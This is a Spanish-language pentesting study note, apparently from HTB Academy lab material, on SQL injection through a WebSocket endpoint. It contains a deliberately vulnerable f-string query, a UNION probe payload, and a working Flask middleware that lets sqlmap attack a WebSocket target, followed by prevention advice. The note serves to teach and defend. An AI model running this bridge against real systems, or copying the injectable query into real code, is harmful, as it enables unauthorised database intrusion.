---
tags:
  - Web/Red-Team
  - Pentesting/Explotacion
  - WebSockets
Descripción: "El patrón del middleware HTTP↔ws que permite apuntar sqlmap, ffuf o Intruder contra un endpoint WebSocket que no hablan de forma nativa"
Fecha de actualización: 2026-12-21
Nota previa: "[[02 - Explotación de XSS vía WebSockets]]"
Nota siguiente: "[[04 - Cross-Site WebSocket Hijacking (CSWH)]]"
Area: "[[WebSockets.base|WebSockets]]"
---

Igual que el [[02 - Explotación de XSS vía WebSockets|XSS]], un input de WebSocket sin sanear que llega a una consulta SQL produce [[00 - Introducción a SQL Injection|SQLi]]. La dificultad extra: <mark style="background: #FFB86CA6;">muchas herramientas de explotación (empezando por `sqlmap`) no hablan WebSocket de forma nativa</mark>, así que hay que puentearlas.

# La vulnerabilidad

Una app muestra los mensajes de un `username` que enviamos por WebSocket. El endpoint `/dbconnector` parsea el JSON y pasa `username` a `query()`:

```python
@sock.route('/dbconnector')
def dbconnector(sock):
    while True:
        data = sock.receive(timeout=1)
        username = json.loads(data).get('username', '')
        messages = query(username)
        # ... devuelve messages o error
```

```python
def query(username):
    # ...
    mycursor.execute(f'SELECT message FROM users WHERE username="{username}"')
    return mycursor.fetchall()
```

<mark style="background: #FF5582A6;">El `username` se concatena con una f-string directamente en la query</mark> → SQLi evidente. Lo confirmamos mandando por el WebSocket un username con un `UNION`:

```text
" UNION SELECT "1
```

# Explotación: puentear sqlmap con un middleware

`sqlmap` es la herramienta para exprimir la SQLi, pero <mark style="background: #FFB8EBA6;">a veces no maneja bien las conexiones WebSocket</mark>. La solución elegante: un **middleware** local que recibe el payload de sqlmap por un **parámetro HTTP GET** normal, abre la conexión WebSocket al objetivo, y reenvía el payload por ella. Así sqlmap cree que ataca un endpoint HTTP clásico.

```python
from flask import Flask, request
from websocket import create_connection
import json

app = Flask(__name__)
WS_URL = 'ws://TARGET/dbconnector'

@app.route('/')
def index():
    req = {'username': request.args.get('username', '')}
    ws = create_connection(WS_URL)
    ws.send(json.dumps(req))
    r = json.loads(ws.recv())
    ws.close()
    return r.get('error') or r['messages']

app.run(host='127.0.0.1', port=8000)
```

Apuntamos sqlmap al middleware:

```shell-session
$ sqlmap -u http://127.0.0.1:8000/?username=htb-stdnt

Parameter: username (GET)
  Type: boolean-based blind
  Type: time-based blind
  Type: UNION query
back-end DBMS: MySQL >= 5.0.12
```

<mark style="background: #8000E1A6;">sqlmap explota la SQLi a través del middleware</mark>, que traduce cada payload HTTP↔WebSocket de forma transparente. Cambiando `WS_URL` al sistema remoto, el mismo comando ataca la app real.

> [!tip]+ El middleware es el patrón general
> `sqlmap` **no** soporta `ws://` de forma nativa, así que el middleware es la vía. Y aunque otra herramienta sí lo soportara, el proxy da <mark style="background: #FFB8EBA6;">control total sobre el handshake</mark> (cabeceras, `Origin`, cookies, formato JSON exacto) y funciona con apps que envuelven el payload en estructuras raras. Es el patrón para usar **cualquier** herramienta HTTP (sqlmap, ffuf, Burp Intruder) contra un endpoint WebSocket: un proxy que traduce HTTP↔ws.

> [!info]+ No solo XSS y SQLi
> Las mismas técnicas aplican a **cualquier** vulnerabilidad de inyección sobre WebSockets: [[00 - Introducción a Command Injection|command injection]], [[01 - Local File Inclusion (LFI)|LFI]], SSTI, etc. Trata cada mensaje WebSocket como un punto de entrada de primer nivel.

# Prevención

- **Consultas parametrizadas** (prepared statements) — nunca f-strings/concatenación. Ver [[09 - Mitigación de SQL Injection|prevención de SQLi]].
- Validar/sanear el input del WebSocket con la misma disciplina que el HTTP.
- ORM con binding de parámetros.

Cerramos las inyecciones sobre WebSockets. El último ataque es específico del protocolo: el [[04 - Cross-Site WebSocket Hijacking (CSWH)|Cross-Site WebSocket Hijacking]].

## Referencias

- PortSwigger — [SQL injection over WebSockets](https://portswigger.net/web-security/websockets)
- HTB Academy — *SQL Injection Fundamentals* ([[00 - Introducción a SQL Injection|base]]) y `sqlmap`
- [websocket-client](https://github.com/websocket-client/websocket-client) (para el middleware)
- HTB Academy — *Modern Web Exploitation Techniques* (base, 2023)
